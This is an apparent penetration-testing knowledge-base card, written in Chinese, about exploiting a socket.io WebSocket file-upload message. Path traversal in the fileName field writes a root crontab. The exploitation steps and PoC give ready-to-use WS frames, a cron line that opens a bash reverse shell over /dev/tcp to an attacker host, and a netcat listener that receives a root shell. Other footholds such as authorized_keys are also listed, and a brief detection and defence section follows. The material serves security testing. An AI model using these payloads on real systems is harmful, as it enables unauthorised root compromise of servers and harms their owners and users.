---
id: web-generic-file-upload-websocket-socketio-uploadfile-filename-traversal-cron
title: WebSocket socket.io uploadFile 任意文件上传：fileName 路径穿越写 /var/spool/cron 定时任务反弹 Shell
type: scenario
domain: web
path: web/generic/file-upload
technique: websocket-socketio-upload-filename-traversal-cron-rce
tags:
- web
- websocket
- socket.io
- file-upload
- path-traversal
- cron
- rce
- reverse-shell
cve: []
severity: critical
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V876
  verified_at: '2026-11-16T21:18:38+08:00'
  notes: 已对照原文及9图核对：WS socket.io帧451-4 uploadFile→433/434，fileName=1.jsp验证扩展名，../../../穿越写/var/spool/cron（原图06/07为nginx，原文文字为root），PNG头+* * * * * cron反弹，nc收uid=0 root。已修正PoC响应JSON括号与cron权限表述。dedup最高候选crond卡为HTTP dir+/etc/cron.d不同入口；PoC未实测
url: /docs/web/generic/file-upload/web-generic-file-upload-websocket-socketio-uploadfile-filename-traversal-cron/
draft: false
kb_aliases:
- WebSocket 任意文件上传
- uploadFile 消息上传
- socket.io 上传路径穿越
- /var/spool/cron 上传
- 客服系统 WebSocket 上传
---

## 一句话结论

采用 WebSocket（socket.io/engine.io 帧格式）上传附件的客服系统，`uploadFile` 消息里的 `fileName` 直接决定落盘路径且不校验 `../` 与扩展名；把它改成 `../../../../../../../../../var/spool/cron/root`（原文截图另一例为 `.../var/spool/cron/nginx`），上传内容为 PNG 头加一行 cron 反弹命令，cron 按该 crontab 用户周期性执行；写 root crontab 即可以 root 执行（原文最终拿到 root Shell）。

## 原理

- **WS 上传协议**：客户端通过 WebSocket 发送文本帧 `451-4["uploadFile",{"file":{"_placeholder":true,"num":0},"fileName":"1.jsp"}]`，随后发送二进制帧作为文件内容；服务端先回 `433[{"useUploadFile":true}]` 表示接受上传，保存后回 `434[{"url":"/1.jsp"}]`。`fileName` 被直接拼进存储路径，未做 `basename`、`realpath`、扩展名白名单或随机改名。
- **路径穿越**：`fileName` 传 `../../../../../../../../../var/spool/cron/root`，从上传根目录逐级跳出到用户 crontab 目录。`/var/spool/cron/<user>` 是 crontab 的用户文件格式（每行：分 时 日 月 周 命令，无用户字段），由 cron 守护进程按文件属主身份加载执行；root 的 crontab 即以 root 执行。原文目标 Web 用户为 nginx 时对应的路径是 `/var/spool/cron/nginx`。
- **cron 触发**：cron 周期性扫描 spool 目录，文件内容中的合法 cron 行会被执行；上传内容以 `\x89PNG` 开头、后接一行 `* * * * * bash -c 'exec bash -i &>/dev/tcp/<ip>/<port> <&1'`，PNG 头所在行对 cron 是无效行（被忽略/记日志），不影响后续有效行执行，同时可绕过按图片类型做的粗校验。
- **为什么选 cron**：目标为 Linux+nginx，上传目录不可 Web 解析、常见语言后门后缀不解析，且站点用 `authorization` 头鉴权使 HTML XSS 价值有限；写入系统定时任务是绕过「脚本不解析」限制、从文件写升级为命令执行的通用路径。上传本身需要有效 WS 会话（授权 APP 测试场景）。
- **成立条件**：Web 进程对 `/var/spool/cron`（或 `/etc/cron.d`）可写（常因服务以 root 运行或目录权限过宽）；cron 服务开启；文件属主/权限能被 cron 接受。

## 触发条件

- 客服/APP 通过 WebSocket（socket.io）提供 `uploadFile` 类附件上传消息，附件内容以二进制帧传输。
- 服务端使用消息中的 `fileName` 拼接落盘路径，未做 `basename`/规范化/扩展名/白名单校验，也不强制改名。
- Web 进程对 `/var/spool/cron` 或 `/etc/cron.d` 有写权限；cron 正在运行。
- 攻击者持有可用的 WS 会话（原文为授权 APP 渗透，请求带 `authorization` 头）。

## 利用步骤

1. 在 APP/浏览器中正常上传一个附件，Burp 的 WebSockets History 抓取 `uploadFile` 文本帧与随后的二进制帧，记录消息格式与帧前缀（如 `451-4`）。
2. 先改 `fileName` 为 `1.jsp` 验证任意扩展名上传，响应 `434["url":"/1.jsp"]` 即说明文件名可控。
3. 按上传根目录层级构造穿越路径，提交 `fileName=../../../../../../../../../var/spool/cron/root`（目标 Web 用户为 nginx 时用 `.../var/spool/cron/nginx`）。
4. 二进制帧内容为 PNG 头 + cron 行：`* * * * * bash -c 'exec bash -i &>/dev/tcp/<攻击IP>/8888 <&1'`。
5. 攻击机 `nc -lvp 8888` 监听，等待 cron 周期触发（约 1 分钟），收到 root Shell 后 `id` 验证。
6. 清理写入的 crontab 文件与痕迹。

## PoC

```text
# 1) WebSocket 文本帧：上传值为 jsp（验证扩展名不受限）
451-4["uploadFile",{"file":{"_placeholder":true,"num":0},"fileName":"1.jsp"}]
# 服务端响应
434[{"url":"/1.jsp"}]

# 2) 路径穿越写 root crontab
451-4["uploadFile",{"file":{"_placeholder":true,"num":0},"fileName":"../../../../../../../../../var/spool/cron/root"}]
# 服务端响应
434[{"url":"../../../../../../../../../var/spool/cron/root"}]
```

```text
# 3) 随后发送的二进制帧内容（PNG 头 + cron 行，\n 分隔）
\x89PNG...
* * * * * bash -c 'exec bash -i &>/dev/tcp/ATTACKER_IP/8888 <&1'
```

```bash
nc -lvp 8888
# 等待约 1 分钟，收到连接：
# [root@iZ18rmg42ajrthZ ~]# id
# uid=0(root) gid=0(root) 组=0(root)
```

说明：帧前缀与字段名来自原文截图（socket.io 风格），`../` 层级需按实际上传根目录调整；未在本机复跑。

## 变体与关联

- **cron 目标路径**：`/var/spool/cron/<user>` 为用户格式；`/etc/cron.d/<name>` 需在行内指定用户（`* * * * * root <cmd>`），见 [[web-generic-file-upload-crond-path-traversal-rce]]。
- **其他落地位置**：对可写用户目录可写 `~/.ssh/authorized_keys`、`.bashrc`、`/etc/profile.d/` 等；上传目录可解析脚本时直接传 WebShell 更简单。
- **WebSocket 测试面**：同一个 `uploadFile` 消息还可测文件名注入、zip 解压、大小限制绕过等（见 [[web-generic-websocket-message-tamper-xss-sqli]] 的 WS 消息篡改方法论）。
- **边界**：服务端对 `fileName` 做 `basename`/realpath 校验、上传根目录无法穿越、Web 进程无 cron 写权限、cron 被禁用或只允许受管任务时失效；cron 文件权限/属主不符合要求时不会执行。

## 检测与防御

- **检测**：WebSocket 帧与上传日志中出现 `../`、绝对路径、cron 目录写入；`/var/spool/cron`、`/etc/cron.d` 出现非运维创建的文件或含 `bash -i`、`/dev/tcp` 的 cron 行；nginx/php 用户进程向 `/var/spool/cron` 写文件的审计事件。
- **防御**：上传文件一律 `basename` 后拼接固定目录并做 realpath 前缀校验；文件名随机化、扩展名白名单；上传目录与应用/系统分离，Web 进程降权运行，禁止对 cron 目录写；cron 目录与系统关键路径加审计（auditd/fanotify）。
